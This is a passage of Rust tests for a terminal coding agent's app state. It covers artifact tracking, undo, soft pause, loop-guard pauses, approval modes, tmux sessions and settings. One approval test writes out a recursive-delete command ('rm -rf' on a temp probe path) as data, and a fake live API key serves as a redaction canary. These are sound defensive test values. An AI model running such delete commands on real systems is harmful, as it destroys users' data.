            id: "read-call".into(),
            name: "read_file".into(),
            arguments: serde_json::json!({"path": "read.txt"}).to_string(),
            status: ToolStatus::Running,
            output: None,
            started_at: Some(chrono::Utc::now()),
        }]),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });

    retain_successful_file_read(&mut state, "read-call", true, false);
    assert!(state.artifact_ledger.is_empty());
    retain_successful_file_read(&mut state, "read-call", true, true);
    assert_eq!(state.artifact_ledger.entries().len(), 1);
    let serialized = serde_json::to_string(&state.artifact_ledger).unwrap();
    assert!(!serialized.contains("artifact-content-sentinel"));
}

#[test]
fn artifacts_command_lists_revalidates_views_and_untracks_metadata_only() {
    let root = tempfile::tempdir().unwrap();
    let root_path = root.path().canonicalize().unwrap();
    let path = root_path.join("artifact.txt");
    std::fs::write(&path, "visible artifact").unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.cwd = root_path.to_string_lossy().into_owned();
    state.workspace =
        workspace::WorkspaceContext::from_primary(root_path.clone(), root_path.clone());
    state.current_model = Some(ModelInfo {
        provider: "local".into(),
        id: "coder".into(),
        display_name: "coder".into(),
    });
    let receipt =
        crate::undo::FileMutationBatchReceipt::single(crate::undo::FileMutationReceipt::new(
            path.clone(),
            "write_file",
            crate::undo::FileState::Missing,
            crate::undo::FileState::Utf8("visible artifact".into()),
        ));
    state
        .artifact_ledger
        .record_mutation_batch(&state.workspace, &receipt, 0, chrono::Utc::now());
    let store = session::SessionStore::new(root_path.join("sessions"));

    manage_artifacts_command(&mut state, &store, "");
    assert!(state
        .pager_content
        .contains("artifact.txt · created · tracked"));
    manage_artifacts_command(&mut state, &store, "inspect 1");
    assert!(state.pager_content.contains("State: available"));
    manage_artifacts_command(&mut state, &store, "view 1");
    assert_eq!(state.pager_content, "visible artifact");

    state.run_capabilities.session_persistence = false;
    manage_artifacts_command(&mut state, &store, "untrack 1");
    assert!(state.artifact_ledger.is_empty());
    assert_eq!(std::fs::read_to_string(path).unwrap(), "visible artifact");
    assert!(state
        .status_message
        .as_deref()
        .is_some_and(|message| message.contains("file unchanged")));
}

#[tokio::test]
async fn post_edit_dispatch_is_quiet_when_no_lsp_is_configured() {
    let root = tempfile::tempdir().unwrap();
    let path = root.path().join("sample.rs");
    let workspace = workspace::WorkspaceContext::discover(root.path()).unwrap();
    let result = execute_tool_dispatch(
        "write_file",
        &serde_json::json!({"path":path.clone(),"content":"fn main() {}\n"}),
        &workspace,
        5,
        sandbox::SandboxMode::PolicyOnly,
        false,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        Some("diagnostic-test"),
        None,
    )
    .await;
    assert!(result.is_success(), "{}", result.model_text());
    assert_eq!(std::fs::read_to_string(&path).unwrap(), "fn main() {}\n");
    assert!(!result.model_text().contains("LSP diagnostics"));
    assert!(result.mutation().is_some());
}

#[test]
fn stale_or_failed_undo_results_do_not_consume_history() {
    let root = tempfile::tempdir().unwrap();
    let path = root.path().join("tracked.txt");
    std::fs::write(&path, "external").unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state
        .undo_stack
        .record(crate::undo::FileMutationReceipt::new(
            path,
            "edit_file",
            crate::undo::FileState::Utf8("before".into()),
            crate::undo::FileState::Utf8("after".into()),
        ));
    let operation = state
        .undo_stack
        .prepare(crate::undo::UndoDirection::Undo)
        .unwrap();
    state.undo_generation = 4;
    state.undo_busy = true;
    assert!(!apply_undo_task_result(
        &mut state,
        UndoTaskResult {
            generation: 3,
            operation: operation.clone(),
            result: Ok(()),
            diagnostics: None,
            durable: None,
        },
    ));
    assert!(state.undo_busy);
    assert!(state
        .undo_stack
        .prepare(crate::undo::UndoDirection::Undo)
        .is_some());

    let error = crate::undo::perform(&operation).unwrap_err();
    assert!(apply_undo_task_result(
        &mut state,
        UndoTaskResult {
            generation: 4,
            operation,
            result: Err(error),
            diagnostics: None,
            durable: None,
        },
    ));
    assert!(!state.undo_busy);
    assert!(state
        .undo_stack
        .prepare(crate::undo::UndoDirection::Undo)
        .is_some());
    assert!(state.undo_stack.redo_is_empty());
    assert_eq!(
        std::fs::read_to_string(root.path().join("tracked.txt")).unwrap(),
        "external"
    );
}

#[test]
fn soft_pause_commands_are_idempotent_and_keep_cancellation_distinct() {
    let root = tempfile::tempdir().unwrap();
    let config_store = ConfigStore::new(root.path().join("config.toml"));
    let config = CaConfig::default_config();
    let session_store = session::SessionStore::new(root.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    let command = |state: &mut AppState, id| {
        execute_command_action(
            state,
            tui::commands::CommandAction {
                id,
                args: String::new(),
            },
            &session_store,
            &config,
            &config_store,
        );
    };

    command(&mut state, tui::commands::CommandId::Pause);
    assert_eq!(state.soft_pause, activity::SoftPauseState::Inactive);
    assert_eq!(
        state.status_message.as_deref(),
        Some("No active turn to pause")
    );

    state.turn_lifecycle.begin();
    command(&mut state, tui::commands::CommandId::Pause);
    assert_eq!(state.soft_pause, activity::SoftPauseState::Requested);
    command(&mut state, tui::commands::CommandId::Pause);
    assert_eq!(state.soft_pause, activity::SoftPauseState::Requested);
    command(&mut state, tui::commands::CommandId::Unpause);
    assert_eq!(state.soft_pause, activity::SoftPauseState::Requested);
    assert_eq!(
        state.status_message.as_deref(),
        Some("Pause has not reached a safe boundary yet")
    );

    assert!(reach_soft_pause(
        &mut state,
        activity::SoftPauseBoundary::Tools
    ));
    assert_eq!(state.turn_lifecycle.phase, activity::ActivityPhase::Paused);
    assert!(state.turn_lifecycle.is_active());
    command(&mut state, tui::commands::CommandId::Pause);
    assert_eq!(
        state.soft_pause,
        activity::SoftPauseState::Paused(activity::SoftPauseBoundary::Tools)
    );
    command(&mut state, tui::commands::CommandId::Unpause);
    assert_eq!(
        state.soft_pause.take_resume(),
        Some(activity::SoftPauseBoundary::Tools)
    );

    state.soft_pause = activity::SoftPauseState::Requested;
    state.soft_pause.clear();
    state.turn_lifecycle.cancel();
    state.outcome_tracker.record_interrupt();
    assert_eq!(state.soft_pause, activity::SoftPauseState::Inactive);
    assert_eq!(
        state.turn_lifecycle.outcome,
        activity::TurnOutcome::Cancelled
    );
}

#[test]
fn completed_tool_boundary_retains_results_without_starting_provider() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    state.soft_pause = activity::SoftPauseState::Requested;
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: String::new(),
        tool_calls: Some(vec![ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "call-1".into(),
            name: "read_file".into(),
            arguments: r#"{"path":"kept.txt"}"#.into(),
            status: ToolStatus::Done,
            output: Some("retained output".into()),
            started_at: None,
        }]),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    let config = CaConfig::default_config();
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let mut provider_task = None;

    continue_after_tool_resolutions(&mut state, &config, &tx, &mut provider_task);

    assert!(provider_task.is_none());
    assert!(rx.try_recv().is_err());
    assert_eq!(state.messages.len(), 1);
    assert_eq!(
        state.messages[0].tool_calls.as_ref().unwrap()[0]
            .output
            .as_deref(),
        Some("retained output")
    );
    assert_eq!(
        state.soft_pause,
        activity::SoftPauseState::Paused(activity::SoftPauseBoundary::Provider)
    );
    assert_eq!(state.turn_lifecycle.phase, activity::ActivityPhase::Paused);
}

fn failing_shadow_command() -> crate::agent::registry::ToolExecutionResult {
    let output = "RAW_COMMAND_OUTPUT_CANARY";
    crate::agent::registry::ToolExecutionResult::Command {
        model_text: output.into(),
        observation: crate::command_output::CommandObservation {
            log_artifact: None,
            build_diagnosis: None,
            command: "false sk-live-SECRETVALUE".into(),
            cwd: "/workspace".into(),
            protected_sources: false,
            network_requested: false,
            status: crate::jobs::JobStatus::Failed { exit_code: Some(1) },
            stdout: output.into(),
            stderr: String::new(),
            stdout_omitted_bytes: 0,
            stderr_omitted_bytes: 0,
            bounded_model_text: output.into(),
        },
        success: false,
        mutation: None,
    }
}

fn assert_same_shadow_pause(left: &AppState, right: &AppState) {
    let left_interaction = left.loop_guard_interaction.as_ref();
    let right_interaction = right.loop_guard_interaction.as_ref();
    assert_eq!(
        left_interaction.map(|item| item.incident.kind),
        right_interaction.map(|item| item.incident.kind)
    );
    assert_eq!(
        left_interaction.map(|item| item.selected),
        right_interaction.map(|item| item.selected)
    );
    assert_eq!(
        left_interaction.map(|item| item.cancel_confirmation),
        right_interaction.map(|item| item.cancel_confirmation)
    );
    assert_eq!(left.status_message, right.status_message);
    assert_eq!(
        left.loop_guard.is_suppressed(),
        right.loop_guard.is_suppressed()
    );
    assert_eq!(
        left.loop_guard_replan_prompt,
        right.loop_guard_replan_prompt
    );
    assert_eq!(left.turn_lifecycle.phase, right.turn_lifecycle.phase);
    assert_eq!(left.soft_pause, right.soft_pause);
    assert_eq!(left.approval, right.approval);
    assert_eq!(
        left.approval_queue.current().is_none(),
        right.approval_queue.current().is_none()
    );
}

fn drive_shadow_pause(enabled: bool, directory: &std::path::Path) -> (Option<String>, AppState) {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    state.stuck_shadow.arm(enabled, directory.to_path_buf());
    let result = failing_shadow_command();
    for _ in 0..3 {
        observe_execution_for_loop_guard_with_call(
            &mut state,
            "run_command",
            r#"{"command":"false sk-live-SECRETVALUE"}"#,
            &result,
        );
    }
    let hint = state.status_message.clone();
    assert!(pause_for_loop_guard_incident(&mut state));
    (hint, state)
}

#[test]
fn stuck_shadow_on_and_off_keep_the_same_pause_and_approval() {
    let off_root = tempfile::tempdir().unwrap();
    let on_root = tempfile::tempdir().unwrap();
    let (off_hint, off_state) = drive_shadow_pause(false, off_root.path());
    let (on_hint, mut on_state) = drive_shadow_pause(true, on_root.path());
    assert!(off_hint.is_none());
    assert_eq!(
        on_hint.as_deref(),
        Some("Loop pattern noted · repeated failed command")
    );
    assert_same_shadow_pause(&off_state, &on_state);
    let interaction = on_state.loop_guard_interaction.as_ref().unwrap();
    assert_eq!(
        interaction.incident.kind,
        loop_guard::LoopIncidentKind::RepeatedFailedCommand
    );
    assert_eq!(interaction.selected, loop_guard::LoopGuardDecision::Replan);
    assert!(!interaction.cancel_confirmation);
    assert_eq!(
        on_state.status_message.as_deref(),
        Some("Low-yield loop paused · choose Replan, Continue, or Cancel")
    );
    let arguments = serde_json::json!({"command": "rm -rf /tmp/ca-shadow-probe"});
    assert!(tool_needs_approval(
        "run_command",
        &arguments,
        &ApprovalMode::Allowlist
    ));
    assert!(!tool_needs_approval(
        "run_command",
        &arguments,
        &ApprovalMode::AutoReview
    ));
    assert!(!tool_needs_approval(
        "run_command",
        &arguments,
        &ApprovalMode::RunEverything
    ));
    let setup = serde_json::json!({});
    assert!(tool_needs_approval(
        "apply_automation_setup",
        &setup,
        &ApprovalMode::Allowlist
    ));
    assert!(tool_needs_approval(
        "apply_automation_setup",
        &setup,
        &ApprovalMode::AutoReview
    ));
    assert!(!tool_needs_approval(
        "apply_automation_setup",
        &setup,
        &ApprovalMode::RunEverything
    ));
    assert!(on_state.approval_queue.current().is_none());
    assert!(!off_root.path().join("pending.jsonl").exists());
    on_state
        .stuck_shadow
        .note_decision(loop_guard::LoopGuardDecision::Continue);
    on_state.turn_lifecycle.complete();
    settle_stuck_shadow(&mut on_state);
    let text = std::fs::read_to_string(on_root.path().join("pending.jsonl")).unwrap();
    assert!(text.contains("\"record\":\"incident\""));
    assert!(text.contains("\"kind\":\"repeated_failed_command\""));
    assert!(text.contains("\"outcome\":\"loop_guard_continue\""));
    assert!(text.contains("\"outcome\":\"completed\""));
    assert!(text.contains("\"turn_id\":"));
    assert!(!text.contains("SECRETVALUE"));
    assert!(!text.contains("RAW_COMMAND_OUTPUT_CANARY"));
    assert!(!text.contains("Failing command"));
    assert_eq!(
        on_state
            .loop_guard_interaction
            .as_ref()
            .map(|item| item.selected),
        Some(loop_guard::LoopGuardDecision::Replan)
    );
    assert!(on_state.approval_queue.current().is_none());
}

#[test]
fn lsp_nudge_shadow_on_and_off_keep_the_same_messages_and_tool_result() {
    let off_root = tempfile::tempdir().unwrap();
    let on_root = tempfile::tempdir().unwrap();
    let result =
        crate::agent::registry::ToolExecutionResult::Success("src/lib.rs:1:parse_config".into());
    let arguments = r#"{"pattern":"parse_config","path":"src/lib.rs"}"#;
    let drive = |enabled: bool, directory: &std::path::Path| {
        let mut state = AppState::new(context::ShellHistory::in_memory());
        state.turn_lifecycle.begin();
        state.messages.push(Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "find parse_config".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        });
        state.lsp_nudge_shadow.arm(enabled, directory.to_path_buf());
        let before_messages = state.messages.clone();
        let before_result = result.model_text().to_string();
        for _ in 0..3 {
            observe_execution_for_loop_guard_with_call(
                &mut state,
                "search_files",
                arguments,
                &result,
            );
        }
        assert_eq!(state.messages.len(), before_messages.len());
        assert_eq!(state.messages[0].content, before_messages[0].content);
        assert_eq!(result.model_text(), before_result);
        assert!(state.status_message.is_none());
        assert!(state.approval_queue.current().is_none());
        state
    };
    let off_state = drive(false, off_root.path());
    let on_state = drive(true, on_root.path());
    assert_eq!(off_state.messages[0].content, on_state.messages[0].content);
    assert_eq!(off_state.status_message, on_state.status_message);
    assert!(!off_root.path().join("pending.jsonl").exists());
    assert!(!on_root.path().join("pending.jsonl").exists());
    assert_eq!(result.model_text(), "src/lib.rs:1:parse_config");
}

#[test]
fn low_yield_incident_preempts_requested_soft_pause_at_provider_boundary() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    state.soft_pause = activity::SoftPauseState::Requested;
    state.pending_loop_incident = Some(loop_guard::LoopIncident {
        kind: loop_guard::LoopIncidentKind::NoProgressStreak,
        evidence: "Four consecutive edit or verification actions showed no progress".into(),
        occurrences: 4,
    });
    let config = CaConfig::default_config();
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let mut provider_task = None;

    continue_after_tool_resolutions(&mut state, &config, &tx, &mut provider_task);

    assert!(provider_task.is_none());
    assert!(rx.try_recv().is_err());
    assert_eq!(
        state.soft_pause,
        activity::SoftPauseState::Paused(activity::SoftPauseBoundary::Provider)
    );
    assert!(state.loop_guard_interaction.is_some());
    assert_eq!(state.turn_lifecycle.phase, activity::ActivityPhase::Paused);
}

#[test]
fn local_wrap_up_unlatches_so_the_next_batch_stops_tools() {
    let root = tempfile::tempdir().unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.cwd = root.path().display().to_string();
    state.turn_lifecycle.begin();
    let _prefix = local_finish::prepare_local_user_message(
        &state.local_finish,
        true,
        root.path(),
        "keep going",
        None,
    );
    let mut first = None;
    for index in 0..4 {
        let incident = state
            .loop_guard
            .observe_batch([loop_guard::LoopObservation::Edit {
                target: format!("src/f{index}.rs"),
                body: format!("unique no progress body {index}"),
                changed: false,
            }]);
        if incident.is_some() {
            first = incident;
        }
    }
    let first = first.expect("no-progress streak");
    assert_eq!(first.kind, loop_guard::LoopIncidentKind::NoProgressStreak);
    state.pending_loop_incident = Some(first);
    assert!(!pause_for_loop_guard_incident(&mut state));
    assert_eq!(
        state.loop_guard_replan_prompt.as_deref(),
        Some(local_finish::WRAP_UP)
    );
    let second = state
        .loop_guard
        .observe_batch([loop_guard::LoopObservation::Edit {
            target: "src/f4.rs".into(),
            body: "unique no progress body 4".into(),
            changed: false,
        }]);
    assert_eq!(
        second.as_ref().map(|incident| incident.kind),
        Some(loop_guard::LoopIncidentKind::NoProgressStreak)
    );
    state.pending_loop_incident = second;
    assert!(pause_for_loop_guard_incident(&mut state));
    assert_eq!(state.status_message.as_deref(), Some(local_finish::REPORT));
    assert_eq!(
        state
            .local_finish
            .lock()
            .unwrap_or_else(|poison| poison.into_inner())
            .admit_edit()
            .unwrap_err(),
        local_finish::REPORT
    );
}

#[tokio::test]
async fn completed_local_turn_baselines_writes_before_the_next_message() {
    let root = tempfile::tempdir().unwrap();
    std::fs::write(root.path().join("notes.txt"), "before").unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    let canonical = root.path().canonicalize().unwrap();
    state.cwd = canonical.display().to_string();
    state.workspace =
        workspace::WorkspaceContext::from_primary(canonical.clone(), canonical.clone());
    state.automatic_review.mutation_ready = true;
    let first = local_finish::prepare_local_user_message(
        &state.local_finish,
        true,
        &canonical,
        "1. read\n2. edit\n3. check\n",
        None,
    );
    assert!(first.contains("notes.txt"));
    std::fs::write(canonical.join("turn.txt"), "during the turn").unwrap();
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: "finished the edit".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    let mut config = CaConfig::default();
    config.agent.review_changes = false;
    config.agent.mutation_sensitivity = false;
    let store_root = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(store_root.path().join("sessions"));
    let (tx, _rx) = mpsc::unbounded_channel();
    let (mut task, mut checkpoint, mut goal) = (None, None, None);
    finalize_completed_plain_response(
        &mut state,
        &config,
        &store,
        &tx,
        &mut task,
        &mut checkpoint,
        &mut goal,
    );
    let later = local_finish::prepare_local_user_message(
        &state.local_finish,
        true,
        &canonical,
        "next",
        None,
    );
    println!("after-finalize={later:?}");
    assert!(later.is_empty(), "{later}");
    std::process::Command::new("touch")
        .args(["-t", "202001010101.01", "turn.txt"])
        .current_dir(&canonical)
        .status()
        .unwrap();
    let outside = local_finish::prepare_local_user_message(
        &state.local_finish,
        true,
        &canonical,
        "after",
        None,
    );
    println!("outside={outside}");
    assert!(outside.contains("turn.txt"));
}

#[test]
fn completed_provider_boundary_retains_tool_call_without_starting_tool() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    state.soft_pause = activity::SoftPauseState::Requested;
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: "I will inspect it.".into(),
        tool_calls: Some(vec![ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "call-1".into(),
            name: "read_file".into(),
            arguments: r#"{"path":"kept.txt"}"#.into(),
            status: ToolStatus::Running,
            output: None,
            started_at: Some(chrono::Utc::now()),
        }]),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    let config = CaConfig::default_config();
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let runner = hooks::HookRunner::new(Vec::new(), sandbox::SandboxMode::PolicyOnly);

    let tool_task = start_completed_tool_batch_or_pause(&mut state, &config, &tx, &runner);

    assert!(tool_task.is_none());
    assert!(rx.try_recv().is_err());
    assert_eq!(state.messages.len(), 1);
    assert_eq!(
        state.messages[0].tool_calls.as_ref().unwrap()[0].status,
        ToolStatus::Running
    );
    assert_eq!(
        state.soft_pause,
        activity::SoftPauseState::Paused(activity::SoftPauseBoundary::Tools)
    );
    assert_eq!(state.turn_lifecycle.phase, activity::ActivityPhase::Paused);
}

#[test]
fn completed_plain_provider_boundary_waits_before_goal_or_turn_finalization() {
    let root = tempfile::tempdir().unwrap();
    let session_store = session::SessionStore::new(root.path().join("sessions"));
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    state.soft_pause = activity::SoftPauseState::Requested;
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: "retained final answer".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    let config = CaConfig::default_config();
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let mut provider_task = None;
    let mut checkpoint_task = None;
    let mut goal_task = None;

    finalize_completed_plain_response_or_pause(
        &mut state,
        &config,
        &session_store,
        &tx,
        &mut provider_task,
        &mut checkpoint_task,
        &mut goal_task,
    );

    assert!(provider_task.is_none());
    assert!(checkpoint_task.is_none());
    assert!(goal_task.is_none());
    assert!(rx.try_recv().is_err());
    assert_eq!(state.messages[0].content, "retained final answer");
    assert_eq!(
        state.soft_pause,
        activity::SoftPauseState::Paused(activity::SoftPauseBoundary::Finalization)
    );
    assert!(state.turn_lifecycle.is_active());
    assert_eq!(state.turn_lifecycle.phase, activity::ActivityPhase::Paused);
}

#[test]
fn terminal_refresh_applies_safe_sorted_snapshot() {
    let mut state = AppState {
        terminal_manager: Some(crate::app::TerminalManagerState {
            sessions: Vec::new(),
            selected_idx: 4,
            filter: String::new(),
            version: None,
            unavailable: false,
            busy: true,
            mode: crate::app::TerminalManagerMode::List,
            kill_confirmation: None,
            notice: None,
            error: None,
        }),
        ..AppState::default()
    };
    apply_terminal_task_result(
        &mut state,
        TerminalTaskResult {
            action: TerminalTaskAction::Refresh,
            result: Ok(TerminalTaskSnapshot {
                version: "tmux 3.5".into(),
                sessions: vec![crate::terminal_sessions::TerminalSession {
                    name: "dev".into(),
                    windows: 2,
                    attached_clients: 0,
                    created_unix: 1,
                }],
            }),
        },
    );
    let manager = state.terminal_manager.unwrap();
    assert!(!manager.busy);
    assert_eq!(manager.version.as_deref(), Some("tmux 3.5"));
    assert_eq!(manager.selected_idx, 0);
    assert_eq!(manager.sessions[0].name, "dev");
}

#[test]
fn terminal_failure_stays_inline_and_unavailable_is_typed() {
    let mut state = AppState {
        terminal_manager: Some(crate::app::TerminalManagerState {
            sessions: Vec::new(),
            selected_idx: 0,
            filter: "keep".into(),
            version: None,
            unavailable: false,
            busy: true,
            mode: crate::app::TerminalManagerMode::List,
            kill_confirmation: None,
            notice: None,
            error: None,
        }),
        ..AppState::default()
    };
    apply_terminal_task_result(
        &mut state,
        TerminalTaskResult {
            action: TerminalTaskAction::Refresh,
            result: Err(crate::terminal_sessions::TerminalSessionError::Unavailable),
        },
    );
    let manager = state.terminal_manager.unwrap();
    assert!(manager.unavailable);
    assert_eq!(manager.filter, "keep");
    assert_eq!(
        manager.error.as_deref(),
        Some("tmux is not installed or is not available on PATH")
    );
}

fn press_settings(state: &mut AppState, code: crossterm::event::KeyCode) {
    assert!(tui::input::handle_event(
        state,
        &tui::event::Event::Key(code, crossterm::event::KeyModifiers::NONE),
        "/tmp/settings-sheet",
    ));
}

fn paste_settings(state: &mut AppState, text: &str) {
    assert!(tui::input::handle_event(
        state,
        &tui::event::Event::Paste(text.to_string()),
        "/tmp/settings-sheet",
    ));
}

fn settings_fixture() -> (tempfile::TempDir, ConfigStore, CaConfig, AppState) {
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("config.toml");
    std::fs::write(
        &path,
        "[ui]\ntheme = \"default\"\ncompact_mode = false\nstatus_indicators = false\n",
    )
    .unwrap();
    let store = ConfigStore::new(&path);
    let config = store.load_with_env(|_| None).unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.ui_theme = config.ui.theme;
    state.screen_reader = crate::ui_settings::screen_reader_enabled(config.ui.screen_reader);
    state.ui_compact_mode = config.ui.compact_mode;
    state.status_indicators_enabled = config.ui.status_indicators;
    state.task_filter_preview_enabled = config.ui.filter_preview;
    state.show_setting_descriptions = config.ui.setting_descriptions;
    (temp, store, config, state)
}

fn open_real_settings(state: &mut AppState, config: &CaConfig, store: &ConfigStore) {
    open_config_hub(state, config, store, String::new());
}

fn visible_setting_labels(state: &AppState) -> Vec<String> {
    state
        .config_hub
        .as_ref()
        .unwrap()
        .visible_items()
        .into_iter()
        .map(|item| item.label.clone())
        .collect()
}

fn select_visible_setting(state: &mut AppState, label: &str) {
    for _ in 0..80 {
        let current = state
            .config_hub
            .as_ref()
            .and_then(|hub| {
                hub.visible_items()
                    .into_iter()
                    .nth(hub.selected_idx)
                    .map(|item| item.label.clone())
            })
            .unwrap_or_default();
        if current == label {
            return;
        }
        press_settings(state, crossterm::event::KeyCode::Down);
    }
    panic!("setting row {label} was not visible");
}

fn selected_setting_value(state: &AppState) -> String {
    state
        .config_hub
        .as_ref()
        .and_then(|hub| {
            hub.visible_items()
                .into_iter()
                .nth(hub.selected_idx)
                .map(|item| item.value.clone())
        })
        .unwrap_or_default()
}

#[test]
fn settings_sheet_unfiltered_rows_follow_the_highlighted_order() {
    let (temp, store, mut config, mut state) = settings_fixture();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    assert!(!config.ui.compact_mode);
    assert!(!config.ui.status_indicators);
    state.ui_compact_mode = true;
    state.status_indicators_enabled = true;
    open_real_settings(&mut state, &config, &store);
    assert!(state.config_hub.as_ref().unwrap().filter.is_empty());
    select_visible_setting(&mut state, "Compact mode");
    assert_eq!(selected_setting_value(&state), "on");
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    let compact = match state.pending_input_action.take() {
        Some(tui::commands::InputAction::SaveCompactMode(enabled)) => enabled,
        other => panic!("live compact mode should save, got {other:?}"),
    };
    assert!(compact);
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveCompactMode(compact),
        &sessions,
        &mut config,
        &store,
    );
    assert!(store.load().unwrap().ui.compact_mode);

    state.status_indicators_enabled = true;
    open_real_settings(&mut state, &config, &store);
    select_visible_setting(&mut state, "Status indicators");
    assert_eq!(selected_setting_value(&state), "on");
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    let indicators = match state.pending_input_action.take() {
        Some(tui::commands::InputAction::SaveStatusIndicators(enabled)) => enabled,
        other => panic!("live status indicators should save, got {other:?}"),
    };
    assert!(indicators);
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveStatusIndicators(indicators),
        &sessions,
        &mut config,
        &store,
    );
    assert!(store.load().unwrap().ui.status_indicators);
    state.status_indicators_enabled = false;
    open_real_settings(&mut state, &config, &store);
    select_visible_setting(&mut state, "Status indicators");
    assert_eq!(selected_setting_value(&state), "off");
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    let indicators = match state.pending_input_action.take() {
        Some(tui::commands::InputAction::SaveStatusIndicators(enabled)) => enabled,
        other => panic!("live status indicators should save the session value, got {other:?}"),
    };
    assert!(!indicators);
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveStatusIndicators(indicators),
        &sessions,
        &mut config,
        &store,
    );
    assert!(!store.load().unwrap().ui.status_indicators);

    for (label, id) in [
        ("Status line", tui::commands::CommandId::Statusline),
        ("Permissions", tui::commands::CommandId::Permissions),
        ("Provider setup", tui::commands::CommandId::Provider),
        ("MCP servers", tui::commands::CommandId::Mcp),
        ("Skills", tui::commands::CommandId::Skills),
        ("Hooks", tui::commands::CommandId::Hooks),
    ] {
        open_real_settings(&mut state, &config, &store);
        assert!(state.config_hub.as_ref().unwrap().filter.is_empty());
        select_visible_setting(&mut state, label);
        press_settings(&mut state, crossterm::event::KeyCode::Enter);
        match state.pending_input_action.take() {
            Some(tui::commands::InputAction::Command(action)) => assert_eq!(action.id, id),
            other => panic!("{label} should queue its own command, got {other:?}"),
        }
    }
}

#[test]
fn settings_sheet_catalog_saves_theme_compact_mode_and_status_indicators() {
    let (temp, store, mut config, mut state) = settings_fixture();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let original_theme = config.ui.theme;
    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "palette");
    assert_eq!(visible_setting_labels(&state), ["Theme"]);
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Char('j'));
    press_settings(&mut state, crossterm::event::KeyCode::Esc);
    assert!(state.pending_input_action.is_none());
    assert!(matches!(
        state.config_hub.as_ref().unwrap().page,
        crate::app::ConfigHubPage::List
    ));
    assert_eq!(store.load().unwrap().ui.theme, original_theme);

    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Char('j'));
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    let chosen = match state.pending_input_action.take() {
        Some(tui::commands::InputAction::SaveTheme(ui_settings::ThemeChoice::Builtin(theme))) => {
            theme
        }
        other => panic!("theme choice should reach SaveTheme, got {other:?}"),
    };
    assert_ne!(chosen, original_theme);
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveTheme(ui_settings::ThemeChoice::Builtin(chosen)),
        &sessions,
        &mut config,
        &store,
    );
    assert_eq!(store.load().unwrap().ui.theme, chosen);
    assert!(store.load().unwrap().ui.user_theme.is_none());
    assert_eq!(config.ui.theme, chosen);

    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "compact mode");
    select_visible_setting(&mut state, "Compact mode");
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    let kept = match state.pending_input_action.take() {
        Some(tui::commands::InputAction::SaveCompactMode(enabled)) => enabled,
        other => panic!("current compact choice should save explicitly, got {other:?}"),
    };
    assert!(!kept);
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveCompactMode(kept),
        &sessions,
        &mut config,
        &store,
    );
    assert!(!store.load().unwrap().ui.compact_mode);

    open_real_settings(&mut state, &config, &store);
    paste_settings(&mut state, "compact mode");
    select_visible_setting(&mut state, "Compact mode");
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    press_settings(&mut state, crossterm::event::KeyCode::Char('k'));
    press_settings(&mut state, crossterm::event::KeyCode::Enter);
    let enabled = match state.pending_input_action.take() {
        Some(tui::commands::InputAction::SaveCompactMode(enabled)) => enabled,
